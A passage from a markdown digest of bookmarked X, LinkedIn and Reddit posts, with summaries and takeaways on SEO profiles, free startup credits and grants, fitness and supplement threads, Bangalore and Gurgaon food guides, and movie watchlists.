  - **Essence:** Oleksii lists 21 sites where you can make a free profile that links to your own site. He gives a Domain Rating for each. The top ones are chromewebstore.google.com 99, pages.github.com 96, Medium 94 and climate.stripe.com 94. Behance, linktr.ee, about.me and G2/Capterra are at 91 to 92. Product Hunt, dev.to and Gumroad are at 90. Smaller ones include indiepa.ge 67 and TrustMRR 78. His reply says the profiles help Google find and trust a new site. Replies correct this. Crunchbase, G2, Capterra, about.me and GitHub help reputation management and AI answers more than SEO. Blog sites such as Medium and Substack help SEO, and LinkedIn articles can be added. One reader asks whether most profile …
  - **Takeaway:** Use it as a checklist for brand profiles. Do not expect direct ranking gains from nofollow links.
  - 🏷 seo, backlinks, domain-rating, geo, profiles
- **[free-for.dev: every free tier for hosting, databases, auth and email on one page](https://x.com/kunal_twts/status/2120053334447120654)**  
  `Kunal` · `2026-11-10` · `39 replies · 93 reposts · 1.3K likes · 2.7K bookmarks · …`
  - **Essence:** Kunal praises free-for.dev, the page that lists free tiers for hosting, databases, auth, email and more. His thread adds a design concept, a pointer to niche lists, and a request to add listings to AppFinder. Replies are mostly more lists: Dev Design Library, utilitihub.com and naijacloud.com. One reader says free databases add seconds to the first request because they sleep. Another says it looks like a maintenance headache. The post got 2,674 bookmarks and 108K views.
  - **Takeaway:** An evergreen list. Check each free tier's current limits before you depend on it.
  - **Try it:** [free-for.dev](https://free-for.dev/) · [appfinder.tech](https://appfinder.tech/) · [devlibraries.com](https://devlibraries.com/)
  - 🏷 free-tier, hosting, indie-hackers, databases, tools
- **[SEO playbook: 5 clicks a month to 21,540 in 16 days, with caveats](https://x.com/noelcetaSEO/status/2123545906733584682)**  
  `Noel Ceta` · `2026-11-19` · `69 replies · 40 reposts · 697 likes · 1,828 bookmarks · …`
  - **Essence:** Noel Ceta says a site went from 5 clicks a month to 21,540 in the first 16 days of November, while, he says, his feed is full of sites down 80% or more after Google's core update (started 10 Nov). His steps: (1) make the exact search phrase the H1 and title, turn H2s into questions and add an FAQ (10 to 17 questions). (2) Fix the basics first: one H1 per page (one page had 11), real links in menus, prerendered pages (response time from 0.5s+ to 0.1-0.2s). (3) Remove duplicate pages (22 product pages shared one title) and redirect the old URLs. (4) One page per comparison search, all built to one spec (136 pages, 8 sections, 6 FAQs, 8+ internal links). (5) Build hubs (16 hubs, 1,500-1,900 …
  - **Takeaway:** Sound on-page SEO basics, but the headline number is unverified. Use the steps, not the claim.
  - 🏷 seo, google-core-update, programmatic-seo, playbook
- **[Macrogrants: $500 to $25K grants by text message, with no application form](https://x.com/AroraBhavyam/status/2130164719290130586)** ⭐  
  `Bhavyam Arora` · `2026-12-08` · `35 replies · 58 reposts · 698 likes · 1,263 bookmarks · …`
  - **Essence:** Bhavyam Arora describes Macrogrants, a program by Will Depue, an ex-OpenAI researcher. It gives grants of $500 to $25K. You need no pitch deck, form or warm intro. You email or text a short description of your project. A rough budget or a link to past work is enough. Approvals take a day or two. The macrogrants.com site says it is a California 501(c)(3) public charity. It also helps with fundraising, technical work, introductions and attention. The first program is Claudestronomy. The tweet says it has a $50K pool for people who use AI agents on public sky data. The claudestronomy.com page now says $100,000. First-timers are welcome. Replies are positive. Three readers say they sent an …
  - **Takeaway:** A fast, low-friction grant for small builders. No deadline is stated, so apply early while the pool is open.
  - **Try it:** [macrogrants.com](https://macrogrants.com/) · [claudestronomy.com](https://claudestronomy.com/)
  - 🏷 grants, funding, macrogrants, claudestronomy, will-depue
- **[A list of free startup credits: Devin, Grok, Claude for OSS, Cloudflare, AWS, Vercel, Neon and more](https://x.com/nex_ify/status/2129950509200986403)** ⭐  
  `Nexx` · `2026-12-07` · `17 replies · 55 reposts · 559 likes · 1,030 bookmarks · …`
  - **Essence:** Nexx lists companies that give free startup credits, AI tools and perks. Some are worth thousands of dollars. AI and developer tools: Devin, Grok builders, Qoder, Claude for OSS and Kimi for Science. Kimi had a deadline of 8 Dec. That date passed. Cloud and infrastructure: Google Cloud, Cloudflare, AWS Activate, NVIDIA, Microsoft, Super Protocol, Together AI, Neon, Vercel and Yandex Cloud. Other perks: CoFound Partners (US, UK and Canada only), xAI credits, PostHog, Notion and the GitHub Startup Program. Three directories are at the end: startupcredits.fyi, startupcreds.com and founden.ai. The post ends with 'save this list'. Replies are thanks, one question about the minimum requirements …
  - **Takeaway:** A one-page index of startup credit programs. Each program has its own eligibility rules, so check them before you apply.
  - **Try it:** [devin.ai/startups](https://devin.ai/startups) · [grok.com/builders](https://grok.com/builders) · [qoder.com/open-source-activity](https://qoder.com/open-source-activity) · [claude.com/contact-sales/claude-for-oss](https://claude.com/contact-sales/claude-for-oss)
  - 🏷 startup-credits, free-credits, cloud, ai-tools, perks
- **[Skye: live 3D radar of 8 Indian airports built from free ADS-B feeds](https://x.com/flick__23/status/2128521152884842749)**  
  `Venkatesh Dhongadi` · `2026-12-03` · `33 replies · 32 reposts · 357 likes · 403 bookmarks · 63.3K …`
  - **Essence:** Venkatesh Dhongadi built Skye after his mother was stuck at BLR airport with no delay updates. Gate screens do not show if a plane is still 200 miles away or on the taxiway. Skye shows eight Indian airports live in 3D, with real traffic, live weather and 60 NM and 250 NM radar. The airports are BLR, DEL, BOM, HYD, MAA, CCU, COK and AMD. In the thread, he explains the backend. It merges the free community ADS-B feeds from adsb.fi, adsb.lol and OpenSky by aircraft ICAO hex. It classifies the flight phase as parked, taxi, takeoff or cruise. It tracks parked gates from OpenStreetMap airport layouts and adds live METAR weather. He has not decided on open source and plans a thread about the …
  - **Takeaway:** A good model for a data-merge side project with a clear user need. The ADS-B sources are free to use for your own version.
  - **Try it:** [skyelive.netlify.app](https://skyelive.netlify.app/) · [adsb.fi](https://adsb.fi/) · [adsb.lol](https://adsb.lol/) · [tinysfo.com](https://tinysfo.com/)
  - 🏷 side-project, ads-b, aviation, 3d, india
- **[SEO reminder: list your brand profiles under sameAs in Organization schema to help Google find your …](https://x.com/tarasshyn/status/2128204729679233100)**  
  `Taras` · `2026-12-02` · `16 replies · 24 reposts · 629 likes · 1,306 bookmarks · …`
  - **Essence:** Taras tells you to put a list of profile links in the sameAs field of your Organization schema. He says it helps Google establish your entity and your KGMID (Knowledge Graph machine ID). The list of links is in an image, so read the image for the exact sites. Replies give practical views. One SEO says it is a slow burn, but once Google knows a brand across the web, it gives a boost. Another added Crunchbase and Slashdot last month and asks if Wikidata moved the result. A law-firm SEO attaches every profile, such as Avvo, Justia and FindLaw, to build authority on high-ranking sites. One reader asks if it really works. No reply shows measured proof.
  - **Takeaway:** A cheap schema change that takes minutes. Add the profile URLs you own, then check if your brand panel changes.
  - 🏷 seo, schema-org, sameas, knowledge-graph, entity
- **[An AEO checklist of about 60 tasks to win answers in ChatGPT, Claude, Gemini and Perplexity](https://x.com/spreadjam/status/2126441489412808894)** ⭐  
  `jam` · `2026-11-27` · `258 replies · 202 reposts · 2,806 likes · 10.2K bookmarks · …`
  - **Essence:** The post answers 'we can handle AEO ourselves' with a long task list. Find what buyers ask ChatGPT. Pull questions from sales calls, support tickets and Reddit. Run hundreds of questions across ChatGPT, Claude, Gemini, Perplexity and Google AI, and compare API answers with the consumer apps. Test other countries. Track mentions, citations and recommendations separately, and compute share of voice. Save every URL that AI cites and find the domains that dominate your niche. Fix crawler blocks in robots.txt and Cloudflare, make pages work without JavaScript, check server logs for AI bots, and keep pricing readable by crawlers. Write honest comparisons and publish original data. A devtool …
  - **Takeaway:** A useful audit list, but also an ad for a paid tool. Use it as a checklist and decide which tasks to run yourself.
  - **Try it:** [spreadjam.com](https://spreadjam.com/)
  - 🏷 aeo, geo, seo, ai-search, checklist
- **[Loops: email is free for open-source projects with under 50,000 contacts](https://x.com/frantzfries/status/2135366241485209606)**  
  `Chris Frantz` · `2026-12-22` · `16 replies · 9 reposts · 151 likes · 101 bookmarks · 13.2K …`
  - **Essence:** Chris Frantz announces that email is now free for open-source companies and links loops.so/open-source. The page says approved projects send unlimited marketing, product and transactional email free while they have under 50,000 subscribed contacts, with no time limit and no Loops branding (the normal plan was $249 a month). A maintainer who can speak for the project applies, and Loops reviews each application and replies by email. An open-core project with a paid version can apply. Above 50,000 contacts, standard prices apply. The regular free plan is 1,000 contacts and 4,000 sends in 30 days. Replies: emailexpert will update its listing, and one user already got the plan.
  - **Takeaway:** Apply with your repository link if you run an open-source project that sends email.
  - **Try it:** [loops.so/open-source](loops.so/open-source)
  - 🏷 loops, email, open-source, free-tier, startups
- **[I built ThreadLens: upload a chat export and see the patterns in any argument](https://www.linkedin.com/feed/update/urn:li:activity:7467073714950434816)**  
  `Vipul Bajaj` · `2026-06-01` · `♥44 · 4 comments`
  - **Essence:** Vipul tells the origin story of ThreadLens: a friend emerged from a fight absolutely sure she was right because she only had screenshots, so he had her drop a full chat export into what he'd been building — and seeing every message and gap, not just her selected ones, changed her view in twenty minutes. The product takes WhatsApp, Telegram or iMessage exports, runs entirely in the browser with no account, and shows who messages first, who waits longer, who apologizes more and who escalates, with an optional AI that only sees what you ask about; it's free. The four replies are light praise and a joke he leans into — 'every group chat has someone who remembers every message and someone who …
  - **Takeaway:** A sharp positioning lesson: sell the product as a neutral referee for arguments, with privacy (local-only, no signup) as the trust unlock for sensitive data.
  - **Try it:** [lnkd.in/gWE76tPa](https://lnkd.in/gWE76tPa)
  - 🏷 side-project, consumer-app, chat-analytics, privacy, product-launch

</details>

<a id="health-fitness-wellness"></a>

## Health, Fitness & Wellness (12)

<details><summary><b>Show 12 entries</b> — Exercise, sleep, supplements, nutrition, mental health, recovery, physical training</summary>

- **['This one' - an unusually large tablet you have to swallow](https://x.com/itsharshag/status/2093305319829160352)**  
  `Harsh Agrawal | itsharshag.com` · `2026-08-28` · `1 reply · 1 repost · 10 likes · 1.4K views · 22 bookmarks`
  - **Essence:** Harsh Agrawal replies to a thread with a photo and 'this one', then adds that the tablet is definitely unusually large and he'll probably get used to it in time. The only visible reply asks how you're meant to swallow it - 'I find it very difficult to swallow'. No further context is captured in the record (image-only reply, 1.4K views).
  - **Takeaway:** Niche supplement/medication sizing gripe; low signal but a reminder that pill size is a real adherence issue.
  - 🏷 supplements, tablets, health-habits
- **[How to intentionally clear your sinuses with a hot shower](https://x.com/PalmyrPar/status/2008308217395200508)**  
  `☀️AliquisNovus☀️` · `2026-01-05` · `10 replies · 39 reposts · 12.3K likes · 313.3K views · 709 …`
  - **Essence:** AliquisNovus asks how to get that nose-clearing effect intentionally - the ideal water temperature, time and where the water should hit. Replies deliver home remedies: steam inhalation, crushed white mints over steaming water for the hardest sneeze, the hottest water you can tolerate aimed at the throat or cupping hands over nose and mouth in the shower, menthol or eucalyptus hung in the shower, and a joke about smoking Newports; 12,294 likes and 709 bookmarks on 313K views.
  - **Takeaway:** A viral, practical sinus-clearing thread - light wellness content with genuinely useful replies.
  - 🏷 sinus-relief, home-remedies, shower-steam, wellness
- **[4 eggs, fruit and whey: breakfast if you earn 1 Lakh+/month](https://x.com/AnshulGains/status/1985542332398408044)**  
  `Dr. Anshul Sadhale` · `2025-11-04` · `72 replies · 83 reposts · 1.4K likes · 65.2K views · 322 …`
  - **Essence:** Dr Anshul Sadhale prescribes the morning: break 4 eggs in a pan, add a fruit plate and a scoop of whey - if you're earning more than 1 lakh per month this breakfast is not at all expensive, make the family breakfast table look like this and invest in your health. His thread justifies it: 4 eggs is about 24g protein and adequate, aim for 1.5g per kg (~100g) if you train, one ICU bed costs 70,000/night (alcohol, smoking, obesity are common admissions), and whole foods mean you don't need whey (though it's convenient and low-calorie). Replies push back on cost (guava at 120/kg plus 16 eggs works out to roughly Rs 7,000/month), say 4 eggs is a bit much for women, question 750mg of daily …
  - **Takeaway:** India-specific protein breakfast guidance with honest cost math in the replies - practical wellness content.
  - 🏷 protein, breakfast, nutrition, india, health
- **[Whole Truth protein powder delivered in 30 minutes in Bangalore](https://x.com/kritikatwtss/status/1983438141076976001)**  
  `Kritika kumari` · `2025-10-29` · `45 replies · 13 reposts · 335 likes · 72.3K views · 139 …`
  - **Essence:** Kritika posts an unsponsored appreciation for The Whole Truth protein powder: ordered while stuck in a cab 30 minutes from home and it arrived before she did - crediting both the brand and the delivery partner; it's her third order and the only protein powder she has ever tried. Her thread says she ordered directly from the website and has never tried others. Replies ask if it was quick commerce, compare Myprotein, one complains their order has been stuck 5 days, and others joke about Bangalore traffic; 335 likes and 139 bookmarks.
  - **Takeaway:** A brand-loyalty and quick-commerce delivery datapoint for Indian protein buyers.
  - 🏷 protein, supplements, quick-commerce, bangalore, brand-loyalty
- **[8 ways to recover like a pro (muscles grow at rest)](https://x.com/joeyyochheim/status/1876640825011994915)** ⭐  
  `Joey Yochheim` · `2025-01-07` · `24 replies · 1.1K likes · 515.8K views`
  - **Essence:** OP's hook: most guys think getting jacked is about grinding in the gym, but recovery is where gains are made, and he runs through eight ways to recover like a pro. The captured thread portion covers the first three - sleep 7-9 hours because muscle is built at rest, drink water (roughly 1oz per lb of bodyweight) for nutrient transport and waste removal, and nail the food basics (slight calorie deficit, 1g protein per lb, whole foods 80% of the time) before worrying about supplements. No reply digest was captured despite 24 replies.
  - **Takeaway:** Standard but solid recovery checklist - 1,513 bookmarks suggests people actually save it.
  - 🏷 recovery, sleep, protein, muscle growth, hydration
- **[Wake up fat today? Everything to do before summer](https://x.com/ChamberofFit/status/1874467024598180215)** ⭐  
  `Chace Chambers` · `2025-01-01` · `137 replies · 27.7K likes · 8.7M views`
  - **Essence:** OP's hook: if he woke up with a big belly and wanted to be unrecognisable by summer 2025, here is everything he would do - the captured thread covers prioritising protein (40g+ per meal, 1g per lb bodyweight), lifting weights 3-5 sessions a week so fat loss doesn't eat muscle, eating nutrient-dense whole foods 90% of the time with a 10% flexibility slice, and shifting to a food-as-fuel mindset. No replies were captured (discussion empty) but the post drew 137 replies, 1,187 reposts, 27.7K likes and 46K bookmarks.
  - **Takeaway:** A viral, screenshot-friendly fat-loss checklist - benchmark for engagement on fitness listicles.
  - 🏷 fat loss, protein, strength training, nutrition, habits
- **[Try this year: no alcohol, eggs, steps, pushups, daily writing](https://x.com/bluewmist/status/1874314285335404934)** ⭐  
  `blue` · `2025-01-01` · `95 replies · 6.7K likes · 384.5K views`
  - **Essence:** OP posts a nine-item annual challenge - no alcohol, 4-6 eggs a day, 3 litres of water, 7-8 hours sleep, 10,000+ steps, 50+ push-ups daily, no sugar at breakfast, 1,000 words written daily, and five gratitude items - and in the self-thread jokes 'sorry to break this to you, but I eat 9 per day and I am fit'. Replies worry about cholesterol, advise picking just one goal rather than all nine, a troll posts an inverted list ending in 'buy bitcoin', someone adds 5-10 minutes of prayer, and another dismisses it as preachy health grindset nonsense.
  - **Takeaway:** Viral New Year's listicle with a lively skeptic/reply section - a good read on habit-thread engagement.
  - 🏷 habits, new year, fitness challenge, writing habit, gratitude
- **[Sleep, exercise, no alcohol, no blue light: the distilled protocol](https://x.com/aniemmadi/status/1873433921888846242)** ⭐  
  `Ani Emmadi` · `2024-12-29` · `61 replies · 3.1K likes · 672.6K views`
  - **Essence:** Replying to Aaron Francis asking whether anyone had distilled all the Huberman/Bryan Johnson/Peter Attia advice, OP lists sleep 8 hours, exercise at least 30 minutes a day, no alcohol (even a single sip), unprocessed high-protein food, no eating 3 hours before bed, avoid blue light - 'profit'. His self-thread adds that physical health spreads positivity and that many report feeling happier emotionally after starting to work out, and clarifies the warning is about ultra-processed and canned foods. Replies add morning sunlight, Bryan Johnson's olive-oil supplement tip, 'fix emotional health first because nothing else matters', missing supplements, and skepticism about the blue-light claim.
  - **Takeaway:** The most endorsed distillation of the longevity-podcast stack, with practical additions in replies.
  - 🏷 longevity, sleep, nutrition, huberman, protocol
- **[5-minute training for a hanging belly](https://x.com/Culture_Desk_/status/1771023213050339800)**  
  `Culture Desk` · `2024-03-22` · `8 replies · 1.4K likes · 372.2K views`
  - **Essence:** OP posts a five-minute routine for a hanging belly consisting of plank, sky touches, kick-butt jumping jacks, bird dog and hopping on a bike (likely demonstrated in attached media that did not extract). No thread continuation or reply discussion was captured beyond two conversation tweets.
  - **Takeaway:** Short saveable workout list; the visual demo is missing from the capture.
  - 🏷 workout, belly fat, home exercise, fitness
- **[6 exercises to get a flat stomach](https://x.com/Culture_Desk_/status/1769207993659257148)**  
  `Culture Desk` · `2024-03-17` · `22 replies · 2.8K likes · 1.1M views`
  - **Essence:** OP posts a listicle promising six exercises for a flat stomach; the captured continuation is only the numbered list markers (1-5), so the actual exercises live in attached media that did not extract. The post itself performed very well - 837 reposts, 2,848 likes, 6,157 bookmarks and over 1M views - but no reply discussion was captured.
  - **Takeaway:** High-reach fitness listicle whose substance is only in the missing images - worth noting for engagement patterns.
  - 🏷 workout, flat stomach, exercise list, fitness
- **[Why magnesium and ashwagandha work better together](https://x.com/LeddyLLC/status/2103474098420777302)**  
  `Leddy` · `2026-09-25` · `26 replies · 1.3K likes · 354.2K views`
  - **Essence:** OP's #ad thread argues each supplement alone fixes only one half of the cortisol problem: magnesium alone only helps overnight clearance (liver enzymes break cortisol down, better sleep, no 3am waking, less puffiness) while daytime production stays high; ashwagandha alone modulates the HPA axis to lower production (calmer, less reactive) but clearance stays slow; together ashwagandha lowers production by day and magnesium accelerates clearance at night. Timing is 'the entire mechanism' - ashwagandha KSM-66 600mg mid-afternoon with lunch, magnesium glycinate 400mg 45 minutes before bed - followed by a week-by-week payoff timeline (sleep deepens week 1-2, calm week 3-4, body composition week …
  - **Takeaway:** Supplement-stack ad dressed as protocol content - useful as a pattern study; treat claims as marketing.
  - 🏷 supplements, cortisol, sleep, ashwagandha, magnesium
- **[This is the worst anti-dandruff shampoo, apparently](https://x.com/CoconutShawarma/status/1983469253656469562)**  
  `Ramen 🍉` · `2025-10-28` · `87 replies · 1.2K likes · 596.2K views`
  - **Essence:** Quote-tweeting his own challenge to show a better anti-dandruff shampoo that actually works, OP declares the pictured one the worst; his self-thread asks followers whether it works and claims bar soap works better. Replies tell him to ask his dermatologist, one reports a similar formula (Ketomac), another is confused because they use that exact product, and the most useful reply explains that ketoconazole treats seborrheic dermatitis, selenium sulfide treats oily mild dandruff and climbazol is for something else - there is no one-for-all solution.
  - **Takeaway:** Light haircare thread, but the active-ingredients distinction in replies is genuinely useful.
  - 🏷 dandruff, shampoo, skincare, dermatology

</details>

<a id="life-relationships-self-improvement"></a>

## Life, Relationships & Self-Improvement (6)

<details><summary><b>Show 6 entries</b> — Relationships, habits, psychology, dating/marriage, soft skills, lifestyle design, motivation</summary>

- **[35k INR desk setup - 'anything to change from here?'](https://x.com/vidit_odedra/status/2070804023511597410)**  
  `vidit._od` · `2026-06-27` · `264 replies · 38 reposts · 976 likes · 276.3K views · 1.3K …`
  - **Essence:** vidit shows his 35,000 INR setup asking what to change; his thread clarifies it's his current setup, that he also writes about CS and nerd stuff, and that his resume is still weak. Replies advise a proper IKEA table and a 2K monitor under 12K, say the chair is decent but the mouse needs batteries every two weeks (get a chargeable one), and to check the keyboard brand's own site for offers; 976 likes and 1,280 bookmarks on 276K views.
  - **Takeaway:** A heavily-saved Indian desk-setup budget with crowd-sourced upgrades - a practical buying reference.
  - 🏷 desk-setup, india, workspace, budgeting
- **[If someone bails from a 5-way Airbnb, do they get their money back?](https://x.com/darrelltalksfi/status/2048034972846653917)**  
  `Darrell Aden` · `2026-04-25` · `318 replies · 124 reposts · 4.1K likes · 2.1M views · 183 …`
  - **Essence:** Darrell asks whether a person who split an Airbnb 5 ways and bails last minute (sick, personal reasons) should get a refund or eat it as a sunk cost; his thread notes people feel some type of way. Replies coalesce around sunk cost - you committed and others budgeted around you - with nuance: the bailing person should still offer to pay while friends overrule and cover them ('a battle of generosity'), flake vs family death changes the answer, and one says you pay for what you agreed to; 4,120 likes and 2.06M views.
  - **Takeaway:** A viral money-etiquette debate with a clear emerging consensus norm - handy for group-trip and fairness product angles.
  - 🏷 money-etiquette, travel, friendships, viral-debate
- **[Pre-2025 list: MacBook Pro, DSA, distributed systems, CMU DB](https://x.com/iTanayVaswani/status/1959995705613013274)**  
  `Tanay Vaswani` · `2025-08-25` · `7 replies · 366 likes · 19K views`
  - **Essence:** OP lists what he wants to achieve before 2025 ends: a MacBook Pro (M4 Pro, 48GB), better algorithmic ability (24 questions), distributed systems, CMU's Intro to and Advanced Database Systems courses, low-level and high-level design, and fluency in C++ and TypeScript. No thread content or discussion was captured beyond the original list.
  - **Takeaway:** A concrete personal tech-growth bucket list - a usable template for planning a learning year.
  - 🏷 goal setting, learning plan, databases, dsa, career growth
- **[8 months of marriage: takeaways for guys](https://x.com/SaadAftab8/status/1948860703755878461)** ⭐  
  `Saad Aftab` · `2025-07-25` · `281 replies · 34.2K likes · 2.3M views`
  - **Essence:** OP shares eight months of nikkah takeaways for men: learn women's skincare and makeup vocabulary (contour, lip oil, brands like Huda) to gift well, baby's breath and fluffy toys make great gifts, control your temperament constantly, post and react to her reels even when not asked, and above all fix your memory with a diary - expensive gifts matter less than meaningful ones. The self-thread continues the list, jokes with angry repliers ('some of you are either incels or really hate happiness'), confirms he's sending his wife another bouquet, and drops an NGL link for anonymous questions. The post drew 281 replies and 34K likes with only 8 captured conversation tweets.
  - **Takeaway:** Viral relationship thread with an unusually specific gift/gesture checklist; light but high-reach.
  - 🏷 marriage, relationships, gifts, habits
- **[Prompt: turn a neuroplasticity article into a 30-day habit-loop plan](https://x.com/benmathew/status/2132125854251823109)**  
  `benmathew` · `2026-12-13` · `4 replies · 6 reposts · 26 likes · 50 bookmarks · 9,978 …`
  - **Essence:** benmathew quotes alexeixbt's article 'Neuroplasticity: How Repetition Quietly Decides Who You Become' and gives a prompt for it. Paste the article link and ask the AI to name three bad neural loops that you repeat without thought, only loops it can back with specific moments from your history. For each loop it gives the trigger, routine and payoff. Then it builds a 30-day plan that breaks the loops one at a time: same trigger, new routine, one daily action under 10 minutes and one number to track. He says he asked his agent to run the schedule and report back in 30 days.
  - **Takeaway:** This works only if the chat has your history. Without it, the AI will guess generic loops.
  - 🏷 neuroplasticity, habits, prompts, 30-day-plan, self-improvement
- **[Make Claude interview you first, before it gives life advice from Dan Koe's article](https://x.com/maheshkonchada2/status/2132483761015251147)**  
  `maheshkonchada2` · `2026-12-14` · `2 replies · 35 reposts · 491 likes · 607 bookmarks · 103.6K …`
  - **Essence:** Many people paste Dan Koe's article 'I'm 30. If you feel lost in your 20s, read this' into Claude. maheshkonchada2 argues that Claude barely knows you, so the advice is a horoscope. His prompt: read the article, do not advise yet, ask 10 questions one at a time about how you spend time, money and attention, and push back on excuses. Then, with no flattery and with evidence, answer six points: (1) lost, on someone else's path or exploring, (2) spectator, cog, hermit or builder, (3) the gap between what you say and what you do, (4) the one belief that keeps you stuck, (5) where you will be in 5 years if nothing changes, and (6) a 7-day experiment instead of a 5-year plan. A reply says you can …
  - **Takeaway:** The interview step is the useful part. It gives the model real data about you.
  - 🏷 prompts, self-reflection, dan-koe, claude, decision-making

</details>

<a id="india-life-city-guides"></a>

## India Life & City Guides (3)

<details><summary><b>Show 3 entries</b> — City guides (Bangalore/Delhi/Gurgaon), food, breweries, travel, India-specific living content, local experiences</summary>

- **[The Burgery In, Indiranagar: buff and chicken burgers worth the trip](https://x.com/ItsAllDandy_/status/2005921572612366697)**  
  `In her sandwich-making era` · `2025-12-30` · `33 replies · 24 reposts · 1.4K likes · 566 bookmarks · …`
  - **Essence:** A straight-up Bangalore burger recommendation: The Burgery In in Indiranagar does buff and chicken burgers, really crispy fries and a peanut butter shake that the poster calls soooo flavorful. In the thread she narrows it to the Ultimate and Frizzled burgers - the Frizzled has a melted crunchy layer of cheese - and says she liked it better than Truffles. Replies are the useful part: one compares it with Smash Guys (good burger, excellent bone-marrow side), another recommends Guerrilla Diner, and a third went for a birthday dinner and called it the best burger of their life. It is a low-stakes bookmark, but a well-validated one.
  - **Takeaway:** A concrete Indiranagar burger pick with enough reply confirmation to trust; go for the Frizzled and the peanut butter shake.
  - 🏷 bangalore, indiranagar, burgers, food, recommendation
- **[An ongoing review of all Microbreweries/ Brewpubs in Gurgaon](https://www.reddit.com/r/gurgaon/comments/t3fdbe/an_ongoing_review_of_all_microbreweries_brewpubs/)** ⭐  
  `u/QuickOriginal` · `2022-02-28` · `↑80 · 33 comments`
  - **Essence:** OP maintains a running, self-imposed-serious review of every Gurgaon microbrewery — visiting in the afternoon, trying dark beer before wheat, rating beer, food, ambience, service and price holistically, with the sheet last updated 30 October 2025 and framed as his 'life's work'. The 33 replies are almost entirely affectionate praise ('Doing God's work', 'you sir are a fine gentleman') plus spot recommendations: Big Pitcher and Clock Tower called out as strong, others saying it pushed them to try the places they'd skipped. Many commenters saved the post as a reference, with the overall sentiment that this is the definitive Gurgaon beer guide.
  - **Takeaway:** A long-lived, methodically updated crowd reference for Gurgaon craft-beer spots — the kind of evergreen local guide worth keeping bookmarked for recommendations.
  - 🏷 gurgaon, microbreweries, beer, city-guide, reviews
- **[Bangalore bucket list?](https://www.reddit.com/r/bangalore/comments/1qyfxp6/bangalore_bucket_list/)** ⭐  
  `u/ayax79` · `2026-02-07` · `↑108 · 136 comments`
  - **Essence:** A visitor from Portland asks what he shouldn't miss in a week of work travel, and 136 replies assemble a crowd-sourced Bangalore itinerary. The top answer (118 upvotes) lists Lalbagh Botanical Garden, Cubbon Park, Vidhana Soudha, Bangalore Palace, Church Street/MG Road nightlife and a pre-6am Nandi Hills sunrise; others add Chitrakala Parishat, Jayanagar and Basavanagudi for the authentic local experience, Vidyarthi Bhavan masala dose and filter coffee, CTR for breakfast over MTR's rush hour, Donne biryani, a Malleshwaram walk, a sunset climb at Savandurga, drinks at The Reservoir, and a museum crawl (MAP, NGMA, Government Museum, Visvesvaraya, Nehru Planetarium). OP engages throughout …
  - **Takeaway:** A ready-made, locally-validated Bangalore itinerary covering parks, heritage, food and museums — instantly usable for a short work trip.
  - 🏷 bangalore, bucket-list, city-guide, food, travel

</details>

<a id="entertainment-culture-fun"></a>

## Entertainment, Culture & Fun (12)

<details><summary><b>Show 12 entries</b> — Memes, TV shows, movies, fun threads, viral discussions, hobbies, internet culture, jokes</summary>

- **['People only pretend to like Breaking Bad' - replies disagree hard](https://x.com/PenielThoy/status/2015742088768295412)**  
  `Peniel.` · `2026-01-25` · `1.5K replies · 848 reposts · 2.9K likes · 785.4K views · …`
  - **Essence:** Peniel claims he tried Breaking Bad three times, couldn't even finish season one, and that people only pretend to like it because it's famous - in reality one of the most boring series ever - quoting a prompt asking what people love but he finds overrated. His thread then tries to farm an engagement group chat. Replies push back hard: it's not for people who need constant action, it doesn't spoon-feed dopamine but watches a normal man rot into a villain, a slow-burn analogy, and 'you stopped at first season'; 1,466 replies but only 2,928 likes and 159 bookmarks on 785K views.
  - **Takeaway:** Textbook rage-bait take - the reply dynamics (huge reply count, low likes) are the interesting part.
  - 🏷 breaking-bad, tv-shows, hot-take, engagement-bait
- **['Drop something so niche' - replies deliver CS and physics trivia](https://x.com/lochan_twt/status/1977425215471718632)**  
  `spidey` · `2025-10-12` · `46 replies · 8 reposts · 192 likes · 16.1K views · 65 …`
  - **Essence:** spidey posts 'drop something so niche' and the thread turns into a trivia dump; his own follow-up is just 'Noice dude interesting'. Replies include genuinely deep asides: at scale, real bottlenecks stop being asymptotic complexity and become memory bandwidth and NUMA locality, Algernon's law on intelligence enhancements, why tensile strength falls with temperature (with a joke about adjusting web fluid), and how Pre-LayerNorm differs between GPT-NeoX/T5 and original GPT-2; 192 likes and 65 bookmarks on 16K views.
  - **Takeaway:** A fun engagement format that surfaces real CS/ML knowledge - a good model for community discussion prompts.
  - 🏷 niche-facts, engagement-thread, computer-science, fun
- **[Crowdsourcing the ultimate tech-bro movies and shows list](https://x.com/ybhrdwj/status/1932320909807005780)** ⭐  
  `Yash Bhardwaj` · `2025-06-10` · `427 replies · 4.8K likes · 636.8K views`
  - **Essence:** OP is compiling a list of tech-bro movies and shows and asks what he missed; his self-thread reacts to the suggestions - mortified to have forgotten Moneyball, arguing Ashton Kutcher IS Steve Jobs, admitting he missed the DeepMind-vs-Lee-Sedol documentary (calling AlphaGo his favourite doc), praising Ready Player One, and insisting anyone discovering The Matrix from a list in 2025 should quit. Replies argue Big Short and Margin Call belong, fight over the 2013 vs 2015 Jobs movies, and add the Kasparov-vs-IBM miniseries, Her, Westworld, The Matrix and Halt and Catch Fire.
  - **Takeaway:** Crowd-curated watchlist with 7,929 bookmarks - the replies are the actual list.
  - 🏷 movies, tv shows, tech culture, watchlist
- **[crazy hero text](https://x.com/saradu/status/1919562743419699614)**  
  `Sara Du` · `2025-05-06` · `30 replies · 916 likes · 94.9K views`
  - **Essence:** OP posts only three words - 'crazy hero text' - evidently reacting to an unusual or badly written landing-page headline (no quote or media survived extraction), and it still drew 30 replies, 916 likes and 732 bookmarks. No self-thread and no reply digest were captured, so the substance of the joke and the reactions are unavailable.
  - **Takeaway:** Context-stripped design joke; useful only as evidence that punchy hero-copy reactions travel far.
  - 🏷 landing page, copywriting, design, joke
- **[100 action movies to watch](https://x.com/HinduMustafa/status/1772553994440696117)**  
  `Jummai` · `2024-03-26` · `80 replies · 960 likes · 226.9K views`
  - **Essence:** OP posts a ranked list of 100 action movies starting with Mad Max: Fury Road, John Wick, Die Hard, The Dark Knight, Gladiator, The Matrix, Inception, Leon, Kill Bill 1 and 2, The Raid, The Bourne Identity, The Terminator films, Predator, Django Unchained, Speed, The Avengers, Crouching Tiger, Braveheart, Raiders of the Lost Ark and more - a reply-style list under a viral movie thread. No discussion digest beyond the parent movie tweet was captured.
  - **Takeaway:** Massive ready-made action watchlist - one of the most-bookmarked (1,761) entertainment lists.
  - 🏷 action movies, watchlist, movies, film
- **['Talk to the CEO for the good story, the CTO for the real one'](https://x.com/SWashishth/status/1554107884090183680)**  
  `Surabhi Washishth✨` · `2022-08-01` · `63 replies · 3.1K likes`
